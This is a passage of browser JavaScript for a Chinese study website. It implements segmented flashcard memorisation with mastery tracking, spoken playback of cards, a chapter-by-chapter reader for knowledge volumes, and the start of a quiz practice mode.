    var more = document.getElementById("wpsMore");
    if (more) more.addEventListener("click", function () {
      WPS_ST.show += 30;
      renderWps();
    });
    /* 站点固定地址：一条可复制的入口，另把 ?doc= / ?set= 还原回来 */
    var ldu = document.getElementById("ldUrl");
    if (ldu) {
      var fixed = LD_URL.path() + "#wps";
      var alt = fixed.replace("/lingdu/", "/tiku-hub/");
      ldu.innerHTML = '<b>题库地址（两条都行）</b>' +
        '<a href="' + escR(fixed) + '">' + escR(fixed.replace(/^https?:\/\//, "")) + "</a>" +
        '<button data-cp="' + escR(fixed) + '">复制</button>' +
        (alt !== fixed ? '<span class="ldurl-alt">旧名</span><a href="' + escR(alt) + '">' +
          escR(alt.replace(/^https?:\/\//, "")) + "</a>" +
          '<button data-cp="' + escR(alt) + '">复制</button>' : "") +
        '<span class="ldurl-n">两条都固定生效：旧名 /tiku-hub/ 自动转到 /lingdu/，参数与锚点都带着。地址栏会随阅读位置变（?doc= 某份、?set= 某套），存下来下次回到原处。</span>';
      ldu.addEventListener("click", function (e) {
        var b = e.target.closest("[data-cp]");
        if (!b) return;
        e.preventDefault();
        LD_URL.copy(b.getAttribute("data-cp"), b);
      });
    }
    /* 独立库页 / ?bank=<库>：地址一打开就落在那一库。
       入口变量在页面里注入，app.js 有可能先跑——所以到点再读一次。 */
    var P;
    try { P = new URLSearchParams(location.search); } catch (e) { P = { get: function () { return null; } }; }
    var entNow = function () {
      return window.__LD_ENTRY__ || (P.get("bank") ? { bank: P.get("bank") } : null);
    };
    setTimeout(function () { var e2 = entNow(); if (e2 && e2.bank) openBankKey(e2.bank); }, 420);
    if (!entNow()) {
      if (P.get("doc")) setTimeout(function () { openDoc(P.get("doc"), P.get("q") || ""); }, 260);
      else if (P.get("set")) setTimeout(function () { gotoSet(P.get("set")); }, 420);
    }
    renderMyRec();
  })();

  /* ---------- 应知应会：知识点卡背诵（2026-12-21）----------
     卡片由已入库题库翻成（tools/build_know.py）：正面是要回忆的问题，背面是要记住的答案。
     分段背诵照搬分段刷题的骨架——一库切段、每段单独记掌握率、没记住的只磨这些；
     差别在于"判分"是人自己给的（记住了 / 没记住），题不判，答案不做成选项。 */
  var KP_SIZE_KEY = "ld.kp.size";
  var KP = {
    cache: {}, lib: null, key: "", cards: [], view: [],
    size: 20, seg: 0, i: 0, back: false, onlyMiss: false,
    round: { ok: {}, miss: {} }, open: false
  };
  var KP_KIND = { fill: "填空", single: "单选", multi: "多选", judge: "判断", qa: "简答" };

  function kpLibraries() { return ((DATA.know || {}).libraries) || []; }
  function kpSizeLoad() {
    var v = parseInt(localStorage.getItem(KP_SIZE_KEY) || "", 10);
    return (v > 0 && v <= 200) ? v : 20;
  }
  function kpSizeSave(v) { try { localStorage.setItem(KP_SIZE_KEY, String(v)); } catch (e) {} }
  function kpKeyOf(key, size, seg) { return "kp|" + key + "|" + size + "|" + seg; }
  function kpRec(key, size, seg) { return (store.kp || {})[kpKeyOf(key, size, seg)] || null; }
  function kpChunks() { return Math.max(1, Math.ceil(KP.cards.length / KP.size)); }
  function kpRange(seg) {
    var from = seg * KP.size, to = Math.min(KP.cards.length, from + KP.size);
    return { from: from, to: to };
  }
  /* 整库掌握率：只算当前每段张数口径下、已经背过的段（最近一轮的平均），不掺没背的 */
  function kpOverallRate(key) {
    var st = store.kp || {}, pre = "kp|" + key + "|", size = kpSizeLoad();
    var done = 0, ok = 0;
    Object.keys(st).forEach(function (k) {
      if (k.indexOf(pre) !== 0) return;
      var p = k.split("|");
      if (parseInt(p[2], 10) !== size) return;
      var r = ((st[k] || {}).rounds || [])[0];
      if (r) { done += r.n || 0; ok += r.ok || 0; }
    });
    return done ? Math.round(ok / done * 100) : null;
  }

  function renderKnowEntry() {
    var box = document.getElementById("knowEntry");
    if (!box) return;
    var libs = kpLibraries();
    if (!libs.length) { box.hidden = true; return; }
    box.hidden = false;
    var lib = libs[0];
    var size = kpSizeLoad();
    var segs = Math.max(1, Math.ceil((lib.count || 0) / size));
    var r = kpOverallRate(lib.key);
    var t = document.getElementById("keTitle");
    var d = document.getElementById("keDesc");
    if (t) t.textContent = lib.name + " · 背知识点";
    if (d) {
      d.textContent = "题库翻成一张张卡：正面是要回忆的问题，翻面看要记住的答案。按段背，" +
        "每段单独记掌握率，没记住的下轮只背这些。共 " + (lib.count || 0) + " 张。";
    }
    var n1 = document.getElementById("keN"), n2 = document.getElementById("keSegN"), n3 = document.getElementById("keRate");
    if (n1) n1.textContent = lib.count || 0;
    if (n2) n2.textContent = segs;
    if (n3) n3.textContent = (r == null ? "—" : r + "%");
  }

  function kpLoadCards(key) {
    if (KP.cache[key]) return Promise.resolve(KP.cache[key]);
    return volFetch("data/know/" + encodeURIComponent(key) + ".json").then(function (d) {
      var cs = (d && d.cards) || [];
      KP.cache[key] = cs;
      return cs;
    });
  }

  function kpOpenLib(key) {
    var libs = kpLibraries();
    var lib = libs.filter(function (l) { return l.key === key; })[0] || libs[0];
    if (!lib) { flashNav("还没有知识点库"); return; }
    KP.key = lib.key; KP.lib = lib;
    KP.size = kpSizeLoad(); KP.seg = 0; KP.i = 0; KP.back = false; KP.onlyMiss = false;
    KP.round = { ok: {}, miss: {} };
    var st = document.getElementById("kpStage");
    if (!st) return;
    st.hidden = false; KP.open = true;
    document.body.style.overflow = "hidden";
    var tt = document.getElementById("kpTitle");
    if (tt) tt.textContent = lib.name;
    var txt = document.getElementById("kpText");
    if (txt) txt.textContent = "正在取知识卡…";
    kpLoadCards(lib.key).then(function (cards) {
      KP.cards = cards;
      kpSegStart(0, false);
    }).catch(function (e) {
      if (txt) txt.textContent = "知识卡没取下来：" + ((e && e.message) || e) + "；检查网络后重试。";
    });
  }

  function kpClose() {
    var st = document.getElementById("kpStage");
    if (st) st.hidden = true;
    KP.open = false;
    kpSpeakStop();
    document.body.style.overflow = "";
    renderKnowEntry();
  }

  function kpSegStart(seg, onlyMiss) {
    var n = KP.cards.length;
    if (!n) return;
    var chunks = kpChunks();
    seg = Math.max(0, Math.min(chunks - 1, seg | 0));
    KP.seg = seg; KP.onlyMiss = !!onlyMiss;
    var rg = kpRange(seg);
    var list = KP.cards.slice(rg.from, rg.to);
    if (onlyMiss) {
      var rec = kpRec(KP.key, KP.size, seg) || {};
      var miss = rec.miss || [];
      var sub = list.filter(function (c) { return miss.indexOf(c.id) > -1; });
      if (!sub.length) { flashNav("这一段没有要重背的卡"); KP.onlyMiss = false; }
      else list = sub;
    }
    KP.view = list; KP.i = 0; KP.back = false;
    KP.round = { ok: {}, miss: {} };
    kpRender();
  }

  function kpStat() {
    var ok = Object.keys(KP.round.ok).length, bad = Object.keys(KP.round.miss).length;
    return { ok: ok, bad: bad, n: KP.view.length, done: ok + bad };
  }

  function kpRender() {
    var st = document.getElementById("kpStage");
    if (!st || st.hidden) return;
    var c = KP.view[KP.i];
    var tag = document.getElementById("kpTag"), no = document.getElementById("kpNo");
    var txt = document.getElementById("kpText"), side = document.getElementById("kpSide");
    var flip = document.getElementById("kpFlip"), prog = document.getElementById("kpProg");
    if (!c) {
      if (txt) txt.textContent = "这一段没有卡。";
      if (side) side.textContent = "";
      return;
    }
    if (tag) tag.textContent = (c.g || "未归类") + " · " + (KP_KIND[c.k] || "知识");
    if (no) no.textContent = "第 " + c.i + " / " + KP.cards.length + " 张" + (c.no ? " · 原题 " + c.no : "");
    if (txt) {
      txt.className = "kp-txt" + (KP.back ? " back" : "");
      txt.textContent = KP.back ? c.b : c.f;
      txt.scrollTop = 0;
    }
    if (side) side.textContent = KP.back ? "点一下回到正面" : "点一下翻面";
    if (flip) flip.textContent = KP.back ? "回到正面" : "翻面";
    var rg = kpRange(KP.seg);
    if (prog) {
      prog.textContent = (KP.i + 1) + " / " + KP.view.length +
        (KP.onlyMiss ? " · 只背没记住" : "") +
        " · 第 " + (KP.seg + 1) + "/" + kpChunks() + " 段（" + (rg.from + 1) + "–" + rg.to + " 张）";
    }
    kpRenderBar();
  }

  function kpRenderBar() {
    var bar = document.getElementById("kpBar");
    if (!bar || bar.hidden) {
      var rec0 = kpRec(KP.key, KP.size, KP.seg) || {};
      if (bar) bar.hidden = false;
      if (bar) bar.classList.toggle("done", !!(rec0.rounds && rec0.rounds.length));
    }
    var rg = kpRange(KP.seg), s = kpStat();
    var rec = kpRec(KP.key, KP.size, KP.seg) || {};
    var last = (rec.rounds || [])[0];
    var rate = s.done ? Math.round(s.ok / s.done * 100) : (last && last.n ? Math.round(last.ok / last.n * 100) : null);
    var e = function (id) { return document.getElementById(id); };
    if (e("kbName")) e("kbName").textContent = "第 " + (KP.seg + 1) + "/" + kpChunks() + " 段";
    if (e("kbRange")) e("kbRange").textContent = (rg.from + 1) + "–" + rg.to + " 张";
    if (e("kbOk")) e("kbOk").textContent = s.ok;
    if (e("kbBad")) e("kbBad").textContent = s.bad;
    if (e("kbRate")) {
      var b = e("kbRate");
      b.textContent = (rate == null ? "—" : rate + "%");
      b.className = rate == null ? "" : (rate >= 90 ? "great" : (rate >= 70 ? "mid" : "bad"));
    }
    var mb = e("kbMissBtn");
    if (mb) {
      var missN = (rec.miss || []).length;
      mb.hidden = !missN;
      mb.textContent = "只背没记住 " + missN;
    }
  }

  function kpGrade(ok) {
    var c = KP.view[KP.i];
    if (!c) return;
    var s = kpStat();
    if (s.n && s.done >= s.n) { flashNav("这一段这一轮已经背完，点「重背本段」或「下一段」"); return; }
    if (ok) { KP.round.ok[c.id] = 1; delete KP.round.miss[c.id]; }
    else { KP.round.miss[c.id] = 1; delete KP.round.ok[c.id]; }
    var s2 = kpStat();
    var all = s2.done >= s2.n;
    if (KP.i < KP.view.length - 1) { KP.i++; KP.back = false; }
    else KP.back = true;
    if (all) kpSettle();
    kpRender();
  }

  /* 一轮背完：记一条轮次（只背没记住的轮不记），并把这一段自己的待背清单独更新 */
  function kpSettle() {
    var s = kpStat();
    if (!s.n) return;
    var k = kpKeyOf(KP.key, KP.size, KP.seg);
    store.kp = store.kp || {};
    var rec = store.kp[k] || { rounds: [], miss: [] };
    if (!KP.onlyMiss) {
      rec.rounds = rec.rounds || [];
      rec.rounds.unshift({ at: Date.now(), n: s.n, ok: s.ok });
      if (rec.rounds.length > 12) rec.rounds.length = 12;
    }
    var miss = (rec.miss || []).slice();
    Object.keys(KP.round.miss).forEach(function (id) { if (miss.indexOf(id) < 0) miss.push(id); });
    Object.keys(KP.round.ok).forEach(function (id) {
      var i = miss.indexOf(id);
      if (i > -1) miss.splice(i, 1);
    });
    rec.miss = miss;
    store.kp[k] = rec;
    persist();
    var rate = Math.round(s.ok / s.n * 100);
    flashNav((KP.onlyMiss ? "只背一轮结束：还剩 " : "本段背完：" + s.ok + "/" + s.n + " 会 · 掌握率 " + rate + "%，待背 ") +
      (KP.onlyMiss ? miss.length + " 张没记住" : miss.length + " 张"));
  }

  function kpMove(d) {
    var j = KP.i + d;
    if (j < 0 || j >= KP.view.length) { flashNav(d < 0 ? "已经是第一张" : "已经是最后一张"); return; }
    KP.i = j; KP.back = false;
    kpSpeakStop();
    kpRender();
  }

  function kpSpeak(text) {
    if (!text) return;
    try {
      if (window.TTSLocal && TTSLocal.ready && TTSLocal.ready()) {
        var rate = Math.max(0.25, Math.min(8, Number((TTS.opt && TTS.opt.rate) || 1) || 1));
        kpSpeakStop();
        TTSLocal.speak(text, { rate: rate });
        return;
      }
      if (window.TTSLocal && TTSLocal.boot) { try { TTSLocal.boot(); } catch (e) {} }
    } catch (e) {}
    try {
      if (window.speechSynthesis) {
        speechSynthesis.cancel();
        var u = new SpeechSynthesisUtterance(text);
        u.lang = "zh-CN";
        speechSynthesis.speak(u);
      }
    } catch (e2) {}
  }
  function kpSpeakStop() {
    try { if (window.TTSLocal && TTSLocal.stop) TTSLocal.stop(); } catch (e) {}
    try { if (window.speechSynthesis) speechSynthesis.cancel(); } catch (e) {}
  }
  /* 念这张：正面只念问题；已经在背面就连答案一起念（背完一遍顺带听一遍正确答案） */
  function kpSayNow() {
    var c = KP.view[KP.i];
    if (!c) return;
    kpSpeak(KP.back ? (c.f + "。答案：" + c.b) : c.f);
  }

  function renderKpSeg() {
    var e = function (id) { return document.getElementById(id); };
    var size = KP.size, chunks = kpChunks();
    var sum = e("kpSegSum");
    var list = e("kpSegList");
    var sizes = e("kpSegSizes");
    if (sizes) {
      Array.prototype.forEach.call(sizes.querySelectorAll(".chip"), function (b) {
        b.classList.toggle("on", parseInt(b.getAttribute("data-n"), 10) === size);
      });
    }
    var nIn = e("kpSegN"); if (nIn && document.activeElement !== nIn) nIn.value = String(size);
    if (e("kpSegMeta")) {
      e("kpSegMeta").textContent = "共 " + KP.cards.length + " 张，按每段 " + size + " 张切成 " + chunks +
        " 段；改数字后段号会跟着变，已背的记录按原段数留着。";
    }
    if (sum) {
      var done = 0, ok = 0, hit = 0, missAll = 0;
      for (var i = 0; i < chunks; i++) {
        var r = kpRec(KP.key, size, i);
        if (!r) continue;
        var last = (r.rounds || [])[0];
        if (last) { done += last.n || 0; ok += last.ok || 0; hit++; }
        missAll += (r.miss || []).length;
      }
      sum.innerHTML = "整库：已背 <b>" + hit + "</b>/" + chunks + " 段 · 已背段掌握率 <b>" +
        (done ? Math.round(ok / done * 100) + "%" : "—") + "</b> · 待背 <b>" + missAll + "</b> 张";
    }
    if (!list) return;
    var html = "";
    for (var s = 0; s < chunks; s++) {
      var rg = kpRange(s), r2 = kpRec(KP.key, size, s) || {};
      var lt = (r2.rounds || [])[0];
      var rate = lt && lt.n ? Math.round(lt.ok / lt.n * 100) : null;
      var cls = rate == null ? "none" : (rate >= 90 ? "great" : (rate >= 70 ? "mid" : "bad"));
      var missN = (r2.miss || []).length;
      html += '<div class="seg-row' + (missN ? " has-wrong" : "") + '" data-kpgo="' + s + '">' +
        '<span class="sr-i">' + (s + 1 < 10 ? "0" : "") + (s + 1) + "</span>" +
        '<span class="sr-rng">' + (rg.from + 1) + "–" + rg.to + " 张</span>" +
        '<span class="sr-rate ' + cls + '">' + (rate == null ? "未背" : rate + "%") + "</span>" +
        '<span class="sr-sub">' + (lt ? ("会 " + lt.ok + " / " + lt.n) : (s === KP.seg ? "当前段" : "")) + "</span>" +
        '<span class="sr-w">' + (missN ? "待背 " + missN : "") + "</span>" +
        '<button class="linkbtn sr-go" type="button" data-kpgo="' + s + '">背这段</button></div>';
    }
    list.innerHTML = html;
  }

  function kpBind() {
    var e = function (id) { return document.getElementById(id); };
    var box = e("knowEntry");
    if (box) box.addEventListener("click", function (ev) {
      if (ev.target.closest && ev.target.closest("#knowOpen")) kpOpenLib(kpLibraries()[0].key);
    });
    if (e("kpExit")) e("kpExit").addEventListener("click", kpClose);
    if (e("kpCard")) e("kpCard").addEventListener("click", function () { KP.back = !KP.back; kpRender(); });
    if (e("kpFlip")) e("kpFlip").addEventListener("click", function () { KP.back = !KP.back; kpRender(); });
    if (e("kpKnow")) e("kpKnow").addEventListener("click", function () { kpGrade(true); });
    if (e("kpMiss")) e("kpMiss").addEventListener("click", function () { kpGrade(false); });
    if (e("kpPrev")) e("kpPrev").addEventListener("click", function () { kpMove(-1); });
    if (e("kpNextB")) e("kpNextB").addEventListener("click", function () { kpMove(1); });
    if (e("kpSay")) e("kpSay").addEventListener("click", kpSayNow);
    if (e("kpStop")) e("kpStop").addEventListener("click", kpSpeakStop);
    if (e("kpSegBtn")) e("kpSegBtn").addEventListener("click", function () {
      if (!KP.cards.length) { flashNav("先打开一个知识库"); return; }
      renderKpSeg(); openOverlay("kpSegOv");
    });
    var bar = e("kpBar");
    if (bar) bar.addEventListener("click", function (ev) {
      var b = ev.target.closest ? ev.target.closest("[data-kb]") : null;
      if (!b) return;
      var what = b.getAttribute("data-kb");
      if (what === "re") kpSegStart(KP.seg, false);
      else if (what === "miss") kpSegStart(KP.seg, true);
      else if (what === "next") kpSegStart(KP.seg + 1, false);
      else if (what === "list") { renderKpSeg(); openOverlay("kpSegOv"); }
    });
    var ov = e("kpSegOv");
    if (ov) ov.addEventListener("click", function (ev) {
      var go = ev.target.closest ? ev.target.closest("[data-kpgo]") : null;
      if (go) {
        var s = parseInt(go.getAttribute("data-kpgo"), 10);
        closeOverlay("kpSegOv");
        kpSegStart(s, false);
        return;
      }
      var chip = ev.target.closest ? ev.target.closest("#kpSegSizes .chip") : null;
      if (chip) {
        KP.size = parseInt(chip.getAttribute("data-n"), 10) || 20;
        kpSizeSave(KP.size);
        if (KP.cards.length) kpSegStart(0, false);
        renderKpSeg();
      }
    });
    var nIn = e("kpSegN");
    if (nIn) nIn.addEventListener("change", function () {
      var v = parseInt(nIn.value, 10);
      if (!(v > 0 && v <= 200)) { nIn.value = String(KP.size); return; }
      KP.size = v;
      kpSizeSave(v);
      if (KP.cards.length) kpSegStart(0, false);
      renderKpSeg();
    });
    document.addEventListener("keydown", function (ev) {
      if (!KP.open) return;
      if (/^(input|textarea|select)$/i.test((ev.target && ev.target.tagName) || "")) return;
      var k = ev.key;
      if (k === " " || k === "Enter") { ev.preventDefault(); KP.back = !KP.back; kpRender(); }
      else if (k === "ArrowLeft") { ev.preventDefault(); kpMove(-1); }
      else if (k === "ArrowRight") { ev.preventDefault(); kpMove(1); }
      else if (k === "1") { ev.preventDefault(); kpGrade(true); }
      else if (k === "2") { ev.preventDefault(); kpGrade(false); }
      else if (k === "Escape") { ev.preventDefault(); kpClose(); }
    });
    renderKnowEntry();
  }
  kpBind();
  window.__LD_OPEN_KNOW = kpOpenLib;

  /* ---------- 阅读器：长文按"读小说"的节奏读（2026-12-21） ----------
     知识卷的两类都走这套：条目型按节、长文型按篇，超长的篇再按字数切章。
     一次只摊一章，字号行距夜里自便，滚到哪记住，下次打开接着读。 */
  var RD_FONT = "ld.rd.font", RD_NIGHT = "ld.rd.night", RD_POS = "ld.rd.pos";
  var RD = { open: false, vol: null, chs: [], i: 0, font: 18, night: false };

  function rdGet(k, d) {
    try { var v = localStorage.getItem(k); return v == null ? d : JSON.parse(v); } catch (e) { return d; }
  }
  function rdSet(k, v) { try { localStorage.setItem(k, JSON.stringify(v)); } catch (e) {} }

  function rdChs(v) {
    var raw = [];
    if (v.articles && v.articles.length) {
      v.articles.forEach(function (a) {
        raw.push({ title: a.title || "未命名", kicker: a.when || "", paras: (a.paras || []).slice(), items: null });
      });
    } else if (v.sections && v.sections.length) {
      v.sections.forEach(function (s) {
        raw.push({
          title: s.title || "未命名", kicker: "", paras: null,
          items: (s.items || []).map(function (it) { return { n: it.n || "", text: it.text || "" }; })
        });
      });
    }
    var out = [], LIMIT = 2200;
    raw.forEach(function (c) {
      var len = 0, k;
      if (c.items) { for (k = 0; k < c.items.length; k++) len += c.items[k].text.length; }
      else { for (k = 0; k < (c.paras || []).length; k++) len += c.paras[k].length; }
      if (len <= LIMIT * 1.9) { out.push(c); return; }
      if (c.items) {
        var bi = [], li = 0, ni = 1;
        c.items.forEach(function (it) {
          bi.push(it); li += it.text.length;
          if (li >= LIMIT) { out.push({ title: c.title + "（" + ni + "）", kicker: c.kicker, paras: null, items: bi }); bi = []; li = 0; ni++; }
        });
        if (bi.length) out.push({ title: c.title + "（" + ni + "）", kicker: c.kicker, paras: null, items: bi });
      } else {
        var bp = [], lp = 0, np = 1;
        (c.paras || []).forEach(function (t) {
          bp.push(t); lp += t.length;
          if (lp >= LIMIT) { out.push({ title: c.title + "（" + np + "）", kicker: c.kicker, paras: bp, items: null }); bp = []; lp = 0; np++; }
        });
        if (bp.length) out.push({ title: c.title + "（" + np + "）", kicker: c.kicker, paras: bp, items: null });
      }
    });
    return out;
  }

  function rdPosAll() { var a = rdGet(RD_POS, {}); return a && typeof a === "object" ? a : {}; }
  function rdPosOf(id) {
    var p = rdPosAll()[id];
    return (p && p.sc) ? p : { last: 0, sc: {} };
  }
  function rdPosPut(id, i, top) {
    var a = rdPosAll(), p = a[id] && a[id].sc ? a[id] : { last: 0, sc: {} };
    p.last = i;
    if (typeof top === "number") p.sc[i] = Math.round(top);
    a[id] = p;
    rdSet(RD_POS, a);
  }

  function rdApplyPref() {
    var ov = document.getElementById("readerOv");
    if (!ov) return;
    ov.style.setProperty("--rd-fs", RD.font + "px");
    ov.classList.toggle("night", !!RD.night);
    var nb = document.getElementById("rdNight");
    if (nb) nb.classList.toggle("on", !!RD.night);
  }

  function rdPaint(restore) {
    var ov = document.getElementById("readerOv");
    if (!ov || ov.hidden || !RD.vol) return;
    var c = RD.chs[RD.i] || { title: "", paras: [] };
    document.getElementById("rdVol").textContent = RD.vol.title || "知识卷";
    document.getElementById("rdCh").textContent = "第 " + (RD.i + 1) + " / " + RD.chs.length + " 章";
    document.getElementById("rdProg").textContent = (RD.i + 1) + " / " + RD.chs.length;
    var html = '<article class="rd-article"><h1>' + esc(c.title) + '</h1>';
    if (c.kicker) html += '<div class="rd-kicker">' + esc(c.kicker) + '</div>';
    if (c.items) {
      html += c.items.map(function (it) {
        return '<p class="rd-item"><b>' + esc(it.n) + '</b>' + esc(it.text) + '</p>';
      }).join("");
    } else {
      html += (c.paras || []).map(function (t) { return '<p>' + esc(t) + '</p>'; }).join("");
    }
    html += '<div class="rd-end">' + (RD.i + 1 < RD.chs.length
      ? '<button class="btn-line" data-rd="next" type="button">读完这章 · 下一章 →</button>'
      : '<span>这卷读到头了</span>') + '</div></article>';
    var b = document.getElementById("rdBody");
    b.innerHTML = html;
    b.scrollTop = restore ? (rdPosOf(RD.vol.id).sc[RD.i] || 0) : 0;
  }

  function rdGo(i) {
    if (!RD.chs.length) return;
    var b = document.getElementById("rdBody");
    if (b && RD.vol) rdPosPut(RD.vol.id, RD.i, b.scrollTop);
    RD.i = Math.max(0, Math.min(RD.chs.length - 1, i));
    rdPaint(false);
    rdPosPut(RD.vol.id, RD.i, 0);
  }

  function rdDir(on) {
    var d = document.getElementById("rdDir");
    if (!d || !RD.vol) return;
    if (on === undefined) on = d.hidden;
    if (!on) { d.hidden = true; return; }
    d.innerHTML = '<div class="rd-dirt"><b>' + esc(RD.vol.title || "知识卷") + '</b><span>' + RD.chs.length + ' 章</span></div>' +
      RD.chs.map(function (c, i) {
        return '<button class="rd-dirrow' + (i === RD.i ? " on" : "") + '" data-rdgo="' + i + '" type="button"><i>' + (i + 1) + '</i>' + esc(c.title) + '</button>';
      }).join("");
    d.hidden = false;
    var cur = d.querySelector(".rd-dirrow.on");
    if (cur && cur.scrollIntoView) cur.scrollIntoView({ block: "center" });
  }

  function rdOpen(id) {
    if (!VOL.idx) {
      /* 常见于从独立页直接进：卷索引还没取过，先把索引取回来再开 */
      volFetch("data/knowledge/index.json").then(function (idx) {
        VOL.idx = idx || { volumes: [] };
        rdOpen(id);
      }).catch(function () { VOL.idx = VOL.idx || { volumes: [] }; rdOpen(id); });
      return;
    }
    var vols = allVols(), meta = null, k;
    for (k = 0; k < vols.length; k++) if (vols[k].id === id) meta = vols[k];
    if (!meta) { flashNav("没找到这卷"); return; }
    var ov = document.getElementById("readerOv");
    if (!ov) return;
    ov.hidden = false;
    RD.open = true;
    document.body.style.overflow = "hidden";
    document.getElementById("rdBody").innerHTML = '<article class="rd-article"><p class="rd-load">正在取卷…</p></article>';
    document.getElementById("rdVol").textContent = meta.title || "知识卷";
    document.getElementById("rdCh").textContent = "";
    document.getElementById("rdProg").textContent = "—";
    rdDir(false);
    var load = meta.local
      ? Promise.resolve(localVols().filter(function (v) { return v.id === id; })[0])
      : volFetch("data/knowledge/" + meta.file);
    load.then(function (v) {
      if (!v) throw new Error("卷没了");
      RD.vol = v;
      RD.vol.id = meta.id;
      RD.chs = rdChs(v);
      if (!RD.chs.length) RD.chs = [{ title: meta.title || "知识卷", paras: ["这卷还没有正文。"] }];
      RD.i = Math.min(rdPosOf(meta.id).last || 0, RD.chs.length - 1);
      rdApplyPref();
      rdPaint(true);
    }).catch(function () {
      document.getElementById("rdBody").innerHTML = '<article class="rd-article"><p class="rd-load">取卷失败，检查网络后重试。</p></article>';
    });
  }

  function rdClose() {
    var ov = document.getElementById("readerOv");
    if (!ov || ov.hidden) return;
    if (RD.vol && RD.open) {
      var b = document.getElementById("rdBody");
      if (b) rdPosPut(RD.vol.id, RD.i, b.scrollTop);
    }
    ov.hidden = true;
    rdDir(false);
    RD.open = false;
    if (document.body.style.overflow === "hidden") document.body.style.overflow = "";
  }

  function rdBind() {
    var ov = document.getElementById("readerOv");
    if (!ov) return;
    RD.font = rdGet(RD_FONT, 18) || 18;
    RD.night = !!rdGet(RD_NIGHT, false);
    rdApplyPref();
    ov.addEventListener("click", function (e) {
      var t = e.target;
      if (t && t.id === "rdDir") { rdDir(false); return; }
      var go = t.closest ? t.closest("[data-rdgo]") : null;
      if (go) { rdGo(parseInt(go.getAttribute("data-rdgo"), 10) || 0); rdDir(false); return; }
      var b = t.closest ? t.closest("[data-rd]") : null;
      if (!b) return;
      var a = b.getAttribute("data-rd");
      if (a === "dir") rdDir();
      else if (a === "font+") { RD.font = Math.min(26, RD.font + 1); rdSet(RD_FONT, RD.font); rdApplyPref(); }
      else if (a === "font-") { RD.font = Math.max(14, RD.font - 1); rdSet(RD_FONT, RD.font); rdApplyPref(); }
      else if (a === "night") { RD.night = !RD.night; rdSet(RD_NIGHT, RD.night); rdApplyPref(); }
      else if (a === "prev") rdGo(RD.i - 1);
      else if (a === "next") rdGo(RD.i + 1);
    });
    var x = document.getElementById("rdExit");
    if (x) x.addEventListener("click", rdClose);
    var body = document.getElementById("rdBody"), tm = 0;
    if (body) body.addEventListener("scroll", function () {
      if (!RD.vol) return;
      clearTimeout(tm);
      tm = setTimeout(function () { rdPosPut(RD.vol.id, RD.i, body.scrollTop); }, 400);
    });
    document.addEventListener("keydown", function (ev) {
      if (ov.hidden) return;
      if (ev.target && /INPUT|TEXTAREA|SELECT/.test(ev.target.tagName)) return;
      var k = ev.key;
      if (k === "Escape") { ev.preventDefault(); if (!document.getElementById("rdDir").hidden) rdDir(false); else rdClose(); }
      else if (k === "ArrowLeft" || k === "PageUp") { ev.preventDefault(); rdGo(RD.i - 1); }
      else if (k === "ArrowRight" || k === "PageDown") { ev.preventDefault(); rdGo(RD.i + 1); }
    });
  }
  if (document.readyState === "loading") document.addEventListener("DOMContentLoaded", rdBind);
  else rdBind();
  window.__LD_OPEN_READ = rdOpen;

  /* ================= 篇式练习（2026-12-21） =================
     一节知识点 = 5 段正文 + 本节 5 道配套题（判断 / 单选 / 多选）。
     读完立刻测本节，判完给原文解析；正确率按首次作答记，重做不刷分。 */
  var PG_POS = "ld.pg.pos", PG_REC = "ld.pg.rec";
  var PG = { idx: null, vol: null, i: 0, sel: {} };

  function pgGet(k, d) {
    try { var v = localStorage.getItem(k); return v ? JSON.parse(v) : d; } catch (e) { return d; }
  }
  function pgPut(k, v) { try { localStorage.setItem(k, JSON.stringify(v)); } catch (e) {} }
  function pgRecAll() { return pgGet(PG_REC, {}); }

  function pgMark(vid, lid, qi, right) {
    var all = pgRecAll(), v = all[vid] || {}, L = v[lid] || { d: 0, r: 0, q: {} };
    var key = "q" + qi;
    if (L.q[key]) return;
    L.q[key] = right ? 1 : 2;
    L.d++; if (right) L.r++;
    v[lid] = L; all[vid] = v; pgPut(PG_REC, all);
  }

  function pgVolStat(vid) {
    var v = pgRecAll()[vid] || {}, d = 0, r = 0, ls = 0;
    for (var k in v) { if (!v.hasOwnProperty(k)) continue; d += v[k].d || 0; r += v[k].r || 0; ls++; }
    return { d: d, r: r, lessons: ls };
  }

  function pgTable(rows) {
    var head = rows[0], body = rows.slice(1);
    var h = '<div class="pg-tw"><table><thead><tr>' +
      head.map(function (c) { return "<th>" + esc(c) + "</th>"; }).join("") +
      "</tr></thead><tbody>";
    body.forEach(function (r) {
      h += "<tr>" + r.map(function (c) { return "<td>" + esc(c) + "</td>"; }).join("") + "</tr>";
    });
    return h + "</tbody></table></div>";
  }

  function pgBlockHtml(b) {
    var h = b.h ? '<h4 class="pg-bh">' + esc(b.h) + "</h4>" : "";
    /* 空行直接丢掉：原文里段落之间本来就靠样式分隔 */
    var t = (b.t || []).filter(function (x) { return x && x.replace(/[\s\u3000]/g, ""); });
    var i = 0;
    while (i < t.length) {
      var ln = t[i];
      /* 表格两种来源：| a | b | 行，或制表符分隔（Word 表格抽成文本时的样子） */
      var isPipe = ln.charAt(0) === "|";
      if (isPipe || ln.indexOf("\t") >= 0) {
        var rows = [];
        while (i < t.length) {
          var cur = t[i];
          if (isPipe ? cur.charAt(0) !== "|" : cur.indexOf("\t") < 0) break;
          var cells = isPipe
            ? cur.replace(/^\||\|$/g, "").split("|").map(function (c) { return c.trim(); })
            : cur.split("\t").map(function (c) { return c.trim(); });
          while (cells.length && cells[cells.length - 1] === "") cells.pop();
          var sep = cells.length > 1 && cells.every(function (c) { return /^:?-{2,}:?$/.test(c) || c === ""; });
          if (!sep && cells.length > 1) rows.push(cells);
          i++;
        }
        if (rows.length) { h += pgTable(rows); continue; }
      }
      if (/^(是什么|为什么|怎么工作|核心配置|配置步骤|验证|常考题型|高频考点|坑点|核心操作|实操要点|关键术语|练习环境|前置依赖|进阶方向)/.test(ln) && ln.length > 8) {
        var p = ln.split(/[：:]/);
        h += '<p class="pg-p"><b>' + esc(p[0]) + "</b>" + esc(ln.slice(p[0].length)) + "</p>";
      } else {
        h += '<p class="pg-p">' + esc(ln) + "</p>";
      }
      i++;
    }
    return h;
  }

  function pgQHtml(q, qi, lid) {
    var st = PG.sel[lid + "#" + qi] || {}, done = st.done;
    var head = '<div class="pg-q' + (done ? (st.ok ? " ok" : " no") : "") + '" data-q="' + qi + '">' +
      '<div class="pg-qq"><span class="pg-tag">' + (q.t === "j" ? "判断" : q.t === "m" ? "多选" : "单选") + "</span>" +
      '<span class="pg-qn">' + (qi + 1) + "</span>" + esc(q.q) + "</div>";
    var opts = q.t === "j" ? ["正确", "错误"] : (q.o || []);
